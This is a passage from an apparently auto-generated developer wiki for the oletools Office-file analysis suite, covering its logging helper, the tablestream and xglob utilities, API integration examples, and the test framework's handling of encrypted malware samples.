Sources: [oletools/common/log_helper/log_helper.py:107-189](), [tests/common/log_helper/log_helper_test_main.py:14-98]()

## Logging Levels

The system supports the standard Python logging levels:

| Level    | Numeric Value | Description                                      |
|----------|---------------|--------------------------------------------------|
| DEBUG    | 10            | Detailed debugging information                   |
| INFO     | 20            | General information about process execution      |
| WARNING  | 30            | Warning about potential issues                   |
| ERROR    | 40            | Errors that prevented an operation from working  |
| CRITICAL | 50            | Critical errors that may cause program termination |

By default, loggers are created with a level higher than CRITICAL (CRITICAL + 1) to ensure they don't produce output when modules are imported.

Sources: [oletools/common/log_helper/log_helper.py:77-83](), [oletools/common/log_helper/log_helper.py:107-116]()

## Special Features

### Silent by Default

When oletools modules are imported by external tools, all logging is silent by default. This is achieved by:
1. Setting a very high log level (CRITICAL + 1)
2. Using a NullHandler which doesn't output anything

This ensures that importing oletools doesn't produce unwanted output in the importing application's logs.

Sources: [oletools/common/log_helper/log_helper.py:107-116](), [tests/common/log_helper/test_log_helper.py:32-39]()

### JSON Logging

The system can format all log output as JSON, which is useful for machine processing:

```json
[
    {"type": "msg", "level": "INFO", "msg": "Processing file example.docx"},
    {"type": "result", "level": "WARNING", "msg": "Found suspicious macro"},
    {"type": "msg", "level": "ERROR", "msg": "Failed to extract embedded object"}
]
```

JSON logging is enabled by passing `use_json=True` to the `enable_logging()` method. The `end_logging()` method ensures that JSON output is properly terminated with a closing bracket.

Sources: [oletools/common/log_helper/_json_formatter.py:1-60](), [oletools/common/log_helper/log_helper.py:118-170](), [tests/common/log_helper/test_log_helper.py:56-112]()

### Warning Capture

The system captures Python warnings and includes them in the log output:

```python
logging.captureWarnings(True)
warn_logger = self.get_or_create_silent_logger('py.warnings')
warn_logger.set_warnings_logger()
```

This ensures that all warnings are consistently formatted and included in the output, whether in text or JSON format.

Sources: [oletools/common/log_helper/log_helper.py:155-158](), [tests/common/log_helper/test_log_helper.py:146-210]()

### Exception Handling

The system installs a global exception hook to ensure proper termination of logging even when unhandled exceptions occur:

```python
sys.excepthook = self._get_except_hook(sys.excepthook)
```

This is particularly important for JSON output, as without proper termination the JSON would be invalid.

Sources: [oletools/common/log_helper/log_helper.py:153](), [oletools/common/log_helper/log_helper.py:190-202](), [tests/common/log_helper/test_log_helper.py:120-128]()

## Integration with Oletools Components

The logging system is used throughout the oletools suite and is a core component that enables consistent logging across all tools.

```mermaid
flowchart LR
    subgraph "Core Analysis Tools"
        olevba["olevba\nVBA Macro Analysis"]
        oleid["oleid\nOLE Security Indicators"]
        mraptor["mraptor\nMalicious Macro Detection"]
        msodde["msodde\nDDE Link Analysis"]
        rtfobj["rtfobj\nRTF Object Analysis"]
    end
    
    subgraph "Logging System"
        logHelper["log_helper"]
    end
    
    logHelper -->|"provides logging for"| olevba
    logHelper -->|"provides logging for"| oleid
    logHelper -->|"provides logging for"| mraptor
    logHelper -->|"provides logging for"| msodde
    logHelper -->|"provides logging for"| rtfobj
```

Each oletools component typically:
1. Creates a silent logger during import
2. Provides an `enable_logging()` function for imported modules
3. Uses the logger for all status, warning, and error messages
4. In the main function, calls `log_helper.enable_logging()` to initialize logging

This pattern ensures consistent behavior whether the tool is run directly or imported by another application.

Sources: [tests/common/log_helper/log_helper_test_main.py:17-25](), [tests/common/log_helper/log_helper_test_imported.py:20-24]()

## Testing

The logging system has comprehensive tests that verify its behavior in various scenarios:

- Silent operation when not enabled
- Text logging when enabled
- JSON logging when enabled
- Handling of warnings
- Handling of exceptions
- Behavior when imported by third-party modules
- Auto-formatting of log messages

These tests ensure that the logging system behaves correctly in all expected use cases.

Sources: [tests/common/log_helper/test_log_helper.py:32-292]()

---

# Page: Utility Components

# Utility Components

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/thirdparty/tablestream/__init__.py](oletools/thirdparty/tablestream/__init__.py)
- [oletools/thirdparty/tablestream/tablestream.py](oletools/thirdparty/tablestream/tablestream.py)
- [oletools/thirdparty/xglob/__init__.py](oletools/thirdparty/xglob/__init__.py)
- [oletools/thirdparty/xglob/xglob.py](oletools/thirdparty/xglob/xglob.py)

</details>



This page documents the utility components in the oletools package, focusing on `tablestream` and `xglob`. These components provide supporting functionality that is used by the core analysis tools to format output and navigate file systems and archives.

For information about other internal components like file type detection or the CLSID database, see [File Type Detection](#4.1) and [CLSID Database](#4.2).

## Overview

The utility components provide essential functionality that isn't specific to Office documents or OLE files, but supports the main tools in their operations. They solve common problems like formatted table display and file system navigation that would otherwise require repetitive code across multiple tools.

```mermaid
graph TD
    subgraph "Utility Components"
        tablestream["tablestream.TableStream\nTable Formatting"]
        xglob["xglob Module\nFile Navigation"]
    end
    
    subgraph "Core Analysis Tools"
        olevba["olevba\nVBA Macro Analysis"]
        oleid["oleid\nOLE Security Indicators"]
        mraptor["mraptor\nMalicious Macro Detection"]
        msodde["msodde\nDDE Link Analysis"]
    end
    
    tablestream --> olevba["Uses for formatted output"]
    tablestream --> oleid["Uses for indicator tables"]
    tablestream --> mraptor["Uses for result tables"]
    
    xglob --> olevba["Uses for file navigation"]
    xglob --> oleid["Uses for file navigation"]
    xglob --> msodde["Uses for file navigation"]
```

Sources: [oletools/thirdparty/tablestream/tablestream.py](), [oletools/thirdparty/xglob/xglob.py]()

## TableStream

The `tablestream` module provides functionality for pretty-printing tabular data to the console or any file-like object. Unlike many table-printing libraries, TableStream writes each row to the output as soon as it is provided, without needing to build the entire table in memory first.

### Key Features

- **Streaming output**: Suitable for large tables or data that takes time to process row by row
- **Text wrapping**: Cell content is wrapped to fit into a maximum width set for each column
- **Multiple styles**: Different border styles can be selected
- **Color support**: Can apply colors to cell content when outputting to a compatible terminal
- **Multi-line content**: Properly handles newlines in cell content
- **Cross-version compatibility**: Works with both Python 2 and 3

### Class Structure

```mermaid
classDiagram
    class TableStyle {
        +header_top: bool
        +header_top_left: str
        +header_top_horiz: str
        +header_top_middle: str
        +header_top_right: str
        +header_sep: bool
        +sep: bool
        +bottom: bool
        +Many other style properties
    }
    
    class TableStyleSlim {
        +header_top_left: ""
        +header_top_right: ""
        +vertical_left: ""
        +vertical_right: ""
        +Other modified style properties
    }
    
    class TableStyleSlimSep {
        +sep: True
    }
    
    class TableStream {
        +column_width: list
        +num_columns: int
        +header_row: list
        +style: TableStyle
        +outfile: file
        +write(s)
        +write_row(row, last, colors)
        +make_line(left, horiz, middle, right)
        +write_header()
        +write_sep()
        +write_bottom()
        +close()
    }
    
    TableStyle <|-- TableStyleSlim : inherits
    TableStyleSlim <|-- TableStyleSlimSep : inherits
    TableStream o-- TableStyle : uses
```

Sources: [oletools/thirdparty/tablestream/tablestream.py:122-230]()

### Table Styles

TableStream comes with three predefined styles:

1. **TableStyle** - Standard style with full borders:
   ```
   +------+---+
   |Header|   |
   +------+---+
   |      |   |
   +------+---+
   ```

2. **TableStyleSlim** - Minimal style with reduced borders:
   ```
   ------+---
   Header|
   ------+---
         |
   ------+---
   ```

3. **TableStyleSlimSep** - Slim style with separators between rows:
   ```
   ------+---
   Header|
   ------+---
         |
   ------+---
         |
   ------+---
   ```

Sources: [oletools/thirdparty/tablestream/tablestream.py:122-230]()

### Usage Example

```python
from oletools.thirdparty.tablestream import TableStream, TableStyleSlim

# Create a table with 3 columns of widths 10, 5, 20
t = TableStream([10, 5, 20], header_row=['Name', 'ID', 'Description'], 
                style=TableStyleSlim)

# Write rows one by one
t.write_row(['Product A', '101', 'First product in series'])
t.write_row(['Product B', '102', 'Enhanced version'])
t.write_row(['Product C', '103', 'Premium version'], colors=['blue', None, 'red'])

# Close the table (adds the bottom border)
t.close()
```

Sources: [oletools/thirdparty/tablestream/tablestream.py:397-405]()

## XGlob

The `xglob` module extends the functionality of Python's standard `glob` module, providing enhanced file navigation capabilities particularly useful for analyzing collections of files or archives.

### Key Features

- **Recursive file listing**: Find files in all subfolders
- **Zip archive support**: List and extract files within zip archives
- **Password handling**: Support for password-protected zip archives
- **Error handling**: Gracefully handles missing files and other errors
- **Unified interface**: Common API for processing both files and archive contents

### Module Structure

```mermaid
flowchart TD
    input["Input: File Paths/Patterns"] --> iter_files["iter_files(files, recursive, zip_password, zip_fname)"]
    
    iter_files --> isGlob{"is_glob(filespec)"}
    isGlob -->|"No, file doesn't exist"| yield_error["Yield PathNotFoundException"]
    
    isGlob -->|"Yes or file exists"| isRecursive{"recursive=True?"}
    isRecursive -->|"Yes"| riglob["riglob(pathname)"]
    isRecursive -->|"No"| glob.iglob["glob.iglob(pathname)"]
    
    riglob --> hasZipPassword{"zip_password not None?"}
    glob.iglob --> hasZipPassword
    
    hasZipPassword -->|"Yes"| zipProcess["Process as zip archive\nziglob(zipfileobj, zip_fname)"]
    hasZipPassword -->|"No"| normalFile["Process as normal file"]
    
    zipProcess --> yield["Yield: (container, filename, data)"]
    normalFile --> yield
    yield_error --> done["Done"]
    yield --> done
```

Sources: [oletools/thirdparty/xglob/xglob.py:123-177]()

### Main Functions

| Function | Description |
|----------|-------------|
| `rglob(path, pattern)` | Recursive glob - finds files in all subfolders matching a pattern |
| `riglob(pathname)` | Recursive iglob - iterator version of rglob |
| `ziglob(zipfileobj, pathname)` | Finds files within a zip archive matching a pattern |
| `iter_files(files, recursive, zip_password, zip_fname)` | Main function that processes files and archives |
| `is_glob(filespec)` | Determines if a file specification is a glob pattern or single filename |

Sources: [oletools/thirdparty/xglob/xglob.py:76-214]()

### Glob Pattern Detection

The `is_glob` function determines if a file specification contains wildcard patterns:

| Pattern | Is Glob? | Description |
|---------|----------|-------------|
| `file_name` | No | Regular filename |
| `file?name` | Yes | Question mark matches any single character |
| `file*` | Yes | Asterisk matches any sequence of characters |
| `file[abc]name` | Yes | Brackets match any character in set |
| `file[?]name` | No | Matches literal "file?name" |
| `file[*]name` | No | Matches literal "file*name" |

Sources: [oletools/thirdparty/xglob/xglob.py:180-214]()

### Usage Example

```python
from oletools.thirdparty.xglob import iter_files

# Process all .doc files in current directory and subdirectories
for container, filename, data in iter_files(['*.doc'], recursive=True):
    if isinstance(data, Exception):
        print(f"Error processing {filename}: {data}")
    elif container is None:  # Regular file (not from zip)
        print(f"Processing file: {filename}")
    else:  # File from inside a zip
        print(f"Processing {filename} from {container}")
```

## Integration in Oletools

The utility components are used throughout the oletools suite to provide consistent functionality and reduce code duplication.

```mermaid
sequenceDiagram
    participant User
    participant Tool as "Oletools Tool (e.g., olevba)"
    participant XGlob as "xglob.iter_files()"
    participant TableStream as "tablestream.TableStream"
    
    User->>Tool: Run with file(s) as arguments
    Tool->>XGlob: Process file arguments
    XGlob-->>Tool: Return file data
    Tool->>Tool: Analyze file content
    Tool->>TableStream: Create table with results
    TableStream-->>User: Display formatted results
```

Sources: [oletools/thirdparty/tablestream/tablestream.py](), [oletools/thirdparty/xglob/xglob.py]()

### Common Usage Pattern

1. A tool receives file arguments from the command line
2. `xglob.iter_files()` is used to process these arguments, handling wildcards and recursively finding files
3. The tool analyzes each file's content
4. Results are formatted using `tablestream.TableStream` for display to the user

This pattern ensures consistent handling of file arguments and formatted output across the entire oletools suite, providing a uniform experience for users while simplifying the codebase.

---

# Page: Developer Documentation

# Developer Documentation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.travis.yml](.travis.yml)
- [oletools/doc/Contribute.html](oletools/doc/Contribute.html)
- [oletools/doc/Contribute.md](oletools/doc/Contribute.md)
- [oletools/doc/olebrowse.html](oletools/doc/olebrowse.html)
- [oletools/doc/olemeta.html](oletools/doc/olemeta.html)
- [oletools/doc/rtfobj.html](oletools/doc/rtfobj.html)
- [tests/__init__.py](tests/__init__.py)
- [tests/rtfobj/__init__.py](tests/rtfobj/__init__.py)
- [tests/rtfobj/test_issue_185.py](tests/rtfobj/test_issue_185.py)
- [tests/test-data/rtfobj/issue_185.rtf.zip](tests/test-data/rtfobj/issue_185.rtf.zip)
- [tests/test_utils/testdata_reader.py](tests/test_utils/testdata_reader.py)

</details>



This document provides essential resources for developers working with the python-oletools codebase. It covers the testing framework, API integration patterns, and development workflow. This documentation is intended for those who want to contribute to the oletools project or integrate the tools into their own applications.

For information about using individual tools as end-users, please refer to the [Overview](#1) page and the documentation for specific tools.

## Development Environment Setup

### Prerequisites

To develop with oletools, you need:

- Python (2.7, 3.5-3.8, PyPy, or PyPy3 as indicated in the Travis configuration)
- Git for version control
- Pip for package management

### Setting Up for Development

1. Clone the repository:
   ```bash
   git clone https://github.com/decalage2/oletools.git
   cd oletools
   ```

2. Install in development mode:
   ```bash
   pip install -e .
   ```

3. Run the tests to verify your setup:
   ```bash
   python setup.py test
   ```

**Development Workflow Diagram**

```mermaid
flowchart TD
    subgraph "Development Workflow"
        Clone["Clone Repository"] --> DevInstall["Install in Development Mode"]
        DevInstall --> RunTests["Run Tests"]
        RunTests --> WritingCode["Write Code/Tests"]
        WritingCode --> VerifyTests["Verify with Tests"]
        VerifyTests --> CreatePR["Create Pull Request"]
    end
    
    subgraph "Continuous Integration"
        CreatePR --> TravisCI["Travis CI"]
        TravisCI --> TestsPassing{"Tests Passing?"}
        TestsPassing -->|Yes| MergePR["Merge PR"]
        TestsPassing -->|No| FixIssues["Fix Issues"]
        FixIssues --> VerifyTests
    end
```

Sources: [.travis.yml:1-21](), [oletools/doc/Contribute.md:1-16]()

## Testing Framework

The oletools project uses a custom testing framework, with special handling for potentially malicious test samples. Because some test files could trigger antivirus alerts, they are stored in encrypted zip files within the repository.

### Test Data Handling

The core of the testing utility is the `testdata_reader` module, which provides functions to safely access test files:

- `read(relative_path)`: Reads contents of an unencrypted test file
- `read_encrypted(relative_path, filename=None)`: Reads contents from an encrypted zip file
- `get_path_from_root(relative_path)`: Converts a path relative to test data directory to an absolute path
- `decrypt_sample(relpath)`: Context manager that temporarily decrypts a sample for testing

**Testing Framework Flow**

```mermaid
flowchart TD
    subgraph "Test Execution Flow"
        Test["Test Case"] --> FileNeeded["Test Needs Sample File"]
        FileNeeded --> IsEncrypted{"Is file encrypted (.zip)?"}
        IsEncrypted -->|Yes| DecryptSample["decrypt_sample(relpath)"]
        IsEncrypted -->|No| ReadFile["read(relative_path)"]
        DecryptSample --> TempFile["Temporary Decrypted File"]
        TempFile --> RunTest["Run Test on File"]
        ReadFile --> RunTest
        RunTest --> Assertions["Test Assertions"]
        Assertions --> Cleanup["Clean Up Temporary Files"]
    end
```

Sources: [tests/test_utils/testdata_reader.py:1-129]()

### Test File Example

Here's an example of how a test case uses the `testdata_reader`:

```python
# Example from tests/rtfobj/test_issue_185.py
def test_skip_space_after_bin_control_word(self):
    data = testdata_reader.read_encrypted(join('rtfobj', 'issue_185.rtf.zip'))
    rtfp = rtfobj.RtfObjParser(data)
    rtfp.parse()
    objects = rtfp.objects
    self.assertTrue(len(objects) == 1)
```

Sources: [tests/rtfobj/test_issue_185.py:1-18]()

### Test Data Organization

The test data is organized by tool, with potentially malicious samples encrypted in zip files with password 'infected-test' (defined in `testdata_reader.py`).

```mermaid
flowchart TD
    subgraph "Test Data Structure"
        TestData["tests/test-data/"] --> ToolDirs["Tool-specific directories"]
        ToolDirs --> OleVBA["olevba/"]
        ToolDirs --> RTFObj["rtfobj/"]
        ToolDirs --> MSODDE["msodde/"]
        ToolDirs --> Others["..."]
    end
    
    subgraph "File Types"
        OleVBA --> VBASamples["VBA Macro Samples"]
        OleVBA --> EncryptedVBA["Encrypted Samples (.zip)"]
        RTFObj --> RTFSamples["RTF Samples"]
        RTFObj --> EncryptedRTF["Encrypted RTF (.rtf.zip)"]
        RTFObj --> Issue185["issue_185.rtf.zip"]
    end
```

Sources: [tests/test-data/rtfobj/issue_185.rtf.zip:1-5](), [tests/test_utils/testdata_reader.py:16-17]()

## API Architecture

The oletools package provides a comprehensive API for analyzing various types of Office files. Each tool in the suite is designed as a standalone module that can be imported and used programmatically.

### Core API Components

```mermaid
flowchart TD
    subgraph "API Components"
        App["Application"] --> OletoolsAPI["oletools API"]
        
        OletoolsAPI --> CoreTools["Core Analysis Tools"]
        CoreTools --> OleVBA["olevba.VBA_Parser"]
        CoreTools --> OleID["oleid.OleID"]
        CoreTools --> MRaptor["mraptor.MacroRaptor"]
        CoreTools --> MSODDE["msodde.process_file"]
        CoreTools --> OleObj["oleobj.find_ole_objects"]
        CoreTools --> RTFObj["rtfobj.RtfObjParser"]
        
        OletoolsAPI --> UtilityModules["Utility Modules"]
        UtilityModules --> FTGuess["ftguess.fileheader"]
        UtilityModules --> CLSIDLookup["common.clsid.lookup"]
        UtilityModules --> LogHelper["log_helper"]
    end
    
    subgraph "Analysis Results"
        OleVBA --> VBAMacros["VBA Macros and Analysis"]
        OleID --> SecurityIndicators["Security Indicators"]
        MRaptor --> MaliciousCode["Malicious Code Detection"]
        MSODDE --> DDELinks["DDE Links"]
        OleObj --> EmbeddedObjects["Embedded Objects"]
        RTFObj --> RTFObjects["RTF Objects"]
    end
```

### Core Tools API

#### olevba

The main class is `VBA_Parser`, which provides methods to extract and analyze VBA macros from Office files:

```python
from oletools import olevba

vba_parser = olevba.VBA_Parser('filename.doc')
if vba_parser.detect_vba_macros():
    # Analyze the macros
    results = vba_parser.analyze_macros()
    for kw_type, keyword, description in results:
        print(f'{kw_type}: {keyword} - {description}')
vba_parser.close()
```

#### oleid

The `OleID` class identifies security indicators in Office files:

```python
from oletools import oleid

oid = oleid.OleID('filename.doc')
indicators = oid.check()
for i in indicators:
    print(f'{i.name}: {i.value} - {i.description}')
```

#### rtfobj

The `RtfObjParser` class parses RTF files and extracts embedded objects:

```python
from oletools import rtfobj

with open('filename.rtf', 'rb') as f:
    data = f.read()
rtf_parser = rtfobj.RtfObjParser(data)
rtf_parser.parse()
for obj in rtf_parser.objects:
    print(f"Object at index {obj.start}: {obj.format}, class {obj.class_name}")
```

## Integration Patterns

When integrating oletools into your applications, there are several common patterns to consider:

### 1. Command Line Integration

You can call oletools command-line tools from your application:

```python
import subprocess

def scan_file_with_olevba(filename):
    try:
        result = subprocess.run(['olevba', filename], 
                               capture_output=True, text=True, check=True)
        return result.stdout
    except subprocess.CalledProcessError as e:
        return f"Error: {e.stderr}"
```

### 2. Direct API Integration

Import and use the oletools modules directly:

```python
from oletools import olevba, mraptor

def scan_for_malicious_macros(filename):
    results = {'macros': False, 'suspicious': False, 'details': []}
    
    try:
        vba_parser = olevba.VBA_Parser(filename)
        if vba_parser.detect_vba_macros():
            results['macros'] = True
            # Use MacroRaptor to check if macros are suspicious
            m = mraptor.MacroRaptor(filename)
            m.scan()
            results['suspicious'] = m.suspicious
            results['details'] = list(vba_parser.analyze_macros())
        vba_parser.close()
    except Exception as e:
        results['error'] = str(e)
    
    return results
```

### 3. Multi-Tool Analysis Pipeline

Chain multiple oletools together for comprehensive analysis:

```mermaid
flowchart LR
    subgraph "Security Analysis Pipeline"
        Input["Input File"] --> FileType["File Type Detection\n(ftguess)"]
        FileType --> OleID["Security Indicators\n(oleid)"]
        
        OleID -->|"Has Macros"| OleVBA["Extract VBA\n(olevba)"]
        OleVBA --> MRaptor["Malicious Macro Detection\n(mraptor)"]
        
        OleID -->|"Has Objects"| ObjectExtraction["Extract Objects\n(oleobj/rtfobj)"]
        
        OleID -->|"Has DDE Links"| MSODDE["DDE Analysis\n(msodde)"]
        
        MRaptor --> Report["Security Report"]
        ObjectExtraction --> Report
        MSODDE --> Report
    end
```

## GUI Development with oletools

The oletools package includes a simple GUI tool `olebrowse` that demonstrates how to create a graphical interface using Tkinter:

```python
# Basic structure for creating a GUI with oletools
import tkinter as tk
from oletools import olevba

def analyze_file():
    filename = filedialog.askopenfilename(
        filetypes=[("Office files", "*.doc;*.xls;*.ppt;*.docm;*.xlsm;*.pptm")])
    if filename:
        try:
            vba_parser = olevba.VBA_Parser(filename)
            results = vba_parser.analyze_macros()
            # Display results in the GUI
            for kw_type, keyword, description in results:
                result_text.insert(tk.END, f"{kw_type}: {keyword} - {description}\n")
            vba_parser.close()
        except Exception as e:
            result_text.insert(tk.END, f"Error: {str(e)}\n")

# Create the main window
root = tk.Tk()
root.title("oletools Analyzer")

# Add GUI elements
analyze_button = tk.Button(root, text="Analyze File", command=analyze_file)
analyze_button.pack(pady=10)

result_text = tk.Text(root)
result_text.pack(pady=10, padx=10, fill=tk.BOTH, expand=True)

root.mainloop()
```

Sources: [oletools/doc/olebrowse.html:1-217]()

## Contributing to oletools

The oletools project welcomes contributions. For detailed guidelines on contributing, see the [Contributing Guide](#1.2).

Key points for contributors:

1. Report issues on the [GitHub issue page](https://github.com/decalage2/oletools/issues)
2. Fork the repository and create a pull request for code contributions
3. Follow the existing code style and documentation patterns
4. Add appropriate tests for any new functionality
5. Ensure all tests pass before submitting a pull request

Sources: [oletools/doc/Contribute.md:1-16](), [oletools/doc/Contribute.html:1-200]()

## API Examples

### Example 1: Processing RTF Files for Embedded Objects

```python
from oletools import rtfobj
import sys

def extract_rtf_objects(filename):
    with open(filename, 'rb') as f:
        data = f.read()
    
    parser = rtfobj.RtfObjParser(data)
    parser.parse()
    
    print(f"Found {len(parser.objects)} embedded objects:")
    
    for index, obj in enumerate(parser.objects):
        print(f"Object #{index+1}:")
        print(f"  Class name: {obj.class_name}")
        print(f"  Size: {len(obj.rawdata)} bytes")
        print(f"  Format: {obj.format}")
        
        # Save the object to a file
        output_filename = f"object_{index}_{obj.format}.bin"
        with open(output_filename, 'wb') as f:
            f.write(obj.rawdata)
        print(f"  Saved to: {output_filename}")

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} rtf_file")
        sys.exit(1)
    
    extract_rtf_objects(sys.argv[1])
```

Sources: [oletools/doc/rtfobj.html:268-281]()

### Example 2: Extracting Metadata from OLE Files

```python
from oletools import olemeta
import sys

def display_metadata(filename):
    meta = olemeta.OleMetadata(filename)
    meta.parse()
    
    print(f"Metadata for {filename}:")
    print(f"  Title: {meta.title}")
    print(f"  Author: {meta.author}")
    print(f"  Creation Date: {meta.create_time}")
    print(f"  Last Modified By: {meta.last_saved_by}")
    print(f"  Last Modified: {meta.last_saved_time}")
    print(f"  Company: {meta.company}")
    print(f"  Comments: {meta.comments}")

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} ole_file")
        sys.exit(1)
    
    display_metadata(sys.argv[1])
```

Sources: [oletools/doc/olemeta.html:1-200]()

## Conclusion

This developer documentation provides the essential information needed to work with the oletools codebase, both as a contributor and as a developer integrating oletools into other applications. The testing framework, API architecture, and integration patterns described here should help you understand how to effectively use and extend the oletools package.

For more detailed documentation on specific tools, please refer to their individual documentation pages linked from the [Overview](#1).

---

# Page: Testing Framework

# Testing Framework

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.travis.yml](.travis.yml)
- [tests/__init__.py](tests/__init__.py)
- [tests/rtfobj/__init__.py](tests/rtfobj/__init__.py)
- [tests/rtfobj/test_is_rtf.py](tests/rtfobj/test_is_rtf.py)
- [tests/rtfobj/test_issue_185.py](tests/rtfobj/test_issue_185.py)
- [tests/test-data/rtfobj/issue_185.rtf.zip](tests/test-data/rtfobj/issue_185.rtf.zip)
- [tests/test_utils/__init__.py](tests/test_utils/__init__.py)
- [tests/test_utils/testdata_reader.py](tests/test_utils/testdata_reader.py)

</details>



This document describes the testing infrastructure for the oletools project, focusing on how tests are organized, how test data is handled (especially encrypted malicious samples), and how to write and run tests. For information about the API reference, see [API Reference](#5.2).

## Test Directory Structure

The oletools testing framework follows a hierarchical organization:

```mermaid
graph TD
    Tests["tests/"] --> TestUtils["test_utils/"]
    Tests --> TestData["test-data/"]
    Tests --> ModuleTests["Module-specific tests"]
    
    TestUtils --> TestDataReader["testdata_reader.py"]
    TestUtils --> UtilsInit["__init__.py"]
    
    ModuleTests --> RtfobjTests["rtfobj/"]
    ModuleTests --> OlevbaTests["olevba/"]
    ModuleTests --> OtherTests["..."]
    
    TestData --> EncryptedFiles["Encrypted samples (.zip)"]
    TestData --> RegularFiles["Regular samples"]
```

Sources: [tests/__init__.py](), [tests/rtfobj/__init__.py](), [tests/test_utils/__init__.py]()

## Test Utilities

The `test_utils` package provides essential utilities for test execution, with a particular focus on handling potentially malicious test files safely.

### testdata_reader Module

This module handles secure access to test data, especially samples that might trigger antivirus software. These problematic samples are stored in encrypted zip files to avoid detection during installation.

```mermaid
flowchart TD
    TestCase["Test Case"] --> UseDecryptSample{"Need file access?"}
    UseDecryptSample -->|"Yes (file path)"| DecryptSample["decrypt_sample()"]
    UseDecryptSample -->|"No (content only)"| UseRead{"Encrypted sample?"}
    
    UseRead -->|"Yes"| ReadEncrypted["read_encrypted()"]
    UseRead -->|"No"| Read["read()"]
    
    DecryptSample --> ContextManager["Context Manager\nyields file_path"]
    ReadEncrypted --> FileContent["File Content"]
    Read --> FileContent
    
    ContextManager --> CleanUp["Auto-cleanup\nafter context exit"]
```

Sources: [tests/test_utils/testdata_reader.py:35-63](), [tests/test_utils/testdata_reader.py:90-129]()

#### Key Functions

| Function | Purpose | Description |
|----------|---------|-------------|
| `read(relative_path)` | Read unencrypted file | Returns content of regular test file |
| `read_encrypted(relative_path, filename=None)` | Read encrypted file | Extracts and returns content from password-protected zip |
| `get_path_from_root(relative_path)` | Get absolute path | Converts test-data relative path to absolute path |
| `loop_over_files(subdir='')` | Iterate through test files | Generator yielding (path, content) for each file |
| `decrypt_sample(relpath)` | Decrypt safely | Context manager for temporary access to decrypted file |

Sources: [tests/test_utils/testdata_reader.py:14-18](), [tests/test_utils/testdata_reader.py:35-129]()

## Test Data Handling

Test data, particularly samples that might trigger antivirus alerts, are handled in a specific way:

1. Malicious samples are stored in zip files with password encryption
2. The encryption password is standardized as `ENCRYPTED_FILES_PASSWORD = 'infected-test'`
3. Samples can be accessed via content (using `read_encrypted()`) or via temporary file (using `decrypt_sample()`)

```mermaid
sequenceDiagram
    participant Test as "Test Function"
    participant Reader as "testdata_reader"
    participant FileSystem as "File System"
    
    Test->>Reader: "decrypt_sample('path/to/sample.zip')"
    Reader->>FileSystem: "Create temporary file"
    Reader->>FileSystem: "Unzip encrypted content"
    Reader->>FileSystem: "Write to temporary file"
    Reader-->>Test: "Yield temporary file path"
    Note over Test: Test runs using the file path
    Test->>Reader: "Context exits"
    Reader->>FileSystem: "Delete temporary file"
```

Sources: [tests/test_utils/testdata_reader.py:16-17](), [tests/test_utils/testdata_reader.py:90-129]()

### Cross-Platform Compatibility

The test utilities handle different Python versions (2.6, 2.7, 3.x) and implementations (CPython, PyPy) with specific code paths:

```python
# Python version-specific imports
if sys.version_info[0] <= 2:
    # Python 2.x
    if sys.version_info[1] <= 6:
        # Python 2.6
        from thirdparty.zipfile27 import is_zipfile
    else:
        # Python 2.7
        from zipfile import is_zipfile
else:
    # Python 3.x+
    from zipfile import is_zipfile
    ENCRYPTED_FILES_PASSWORD = ENCRYPTED_FILES_PASSWORD.encode()
```

Sources: [tests/test_utils/testdata_reader.py:19-32]()

## Writing Tests

Tests in oletools use the standard Python `unittest` framework. Here's a typical test structure:

```mermaid
classDiagram
    class unittest.TestCase {
        +setUp()
        +tearDown()
        +assertTrue()
        +assertEqual()
        +assertRaises()
    }
    
    class TestIsRtf {
        +test_bytearray()
        +test_bytes()
        +test_tuple()
        +test_iterable()
        +test_files()
    }
    
    unittest.TestCase <|-- TestIsRtf
```

Sources: [tests/rtfobj/test_is_rtf.py:15-65]()

### Test Case Example

The following example shows a test case for the `rtfobj.is_rtf` function:

```python
class TestIsRtf(unittest.TestCase):
    def test_bytearray(self):
        """ test that is_rtf works with bytearray """
        self.assertTrue(is_rtf(bytearray(RTF_MAGIC + b'asdfasdfasdfasdfasdf')))
        self.assertFalse(is_rtf(bytearray(RTF_MAGIC.upper() + b'asdfasdasdff')))
        self.assertFalse(is_rtf(bytearray(b'asdfasdfasdfasdfasdfasdfsdfsdfa')))
```

Sources: [tests/rtfobj/test_is_rtf.py:15-22]()

### Using Encrypted Test Data

When testing with potentially malicious samples, use the `testdata_reader` module:

```python
# Example from test_issue_185.py
def test_skip_space_after_bin_control_word(self):
    data = testdata_reader.read_encrypted(join('rtfobj', 'issue_185.rtf.zip'))
    rtfp = rtfobj.RtfObjParser(data)
    rtfp.parse()
    objects = rtfp.objects
    
    self.assertTrue(len(objects) == 1)
```

Sources: [tests/rtfobj/test_issue_185.py:8-14]()

## Running Tests

Tests can be executed in different ways depending on the context:

### Local Test Execution

```bash
# Run all tests
python setup.py test

# Alternative: use unittest directly
python -m unittest discover
```

### CI Integration

The project uses Travis CI for continuous integration testing across multiple Python versions:

```mermaid
flowchart TD
    TravisCI["Travis CI"] --> TestMatrix["Test Matrix"]
    TestMatrix --> Python27["Python 2.7"]
    TestMatrix --> Python35["Python 3.5"]
    TestMatrix --> Python36["Python 3.6"]
    TestMatrix --> Python37["Python 3.7"]
    TestMatrix --> Python38["Python 3.8"]
    TestMatrix --> PyPy["PyPy"]
    TestMatrix --> PyPy3["PyPy3"]
    
    Python27 --> RunTests["python setup.py test"]
    Python35 --> RunTests
    Python36 --> RunTests
    Python37 --> RunTests
    Python38 --> RunTests
    PyPy --> RunTests
    PyPy3 --> RunTests
```

Sources: [.travis.yml:1-21]()

## Test Data Storage

### Encrypted Sample Files

Problematic test samples that might trigger antivirus software are stored in encrypted zip files:

1. The standard password is `ENCRYPTED_FILES_PASSWORD = 'infected-test'`
2. Files are organized by module in the `tests/test-data/` directory
3. For Python 3.x compatibility, the password is encoded to bytes

Sources: [tests/test_utils/testdata_reader.py:16-17](), [tests/test_utils/testdata_reader.py:30-32]()

### Example Test Data File

```
tests/test-data/rtfobj/issue_185.rtf.zip  # Encrypted test file for issue #185
```

Sources: [tests/test-data/rtfobj/issue_185.rtf.zip]()

## Best Practices for Adding New Tests

1. Place module-specific tests in a subdirectory of `tests/` named after the module
2. Use the standard `unittest` framework
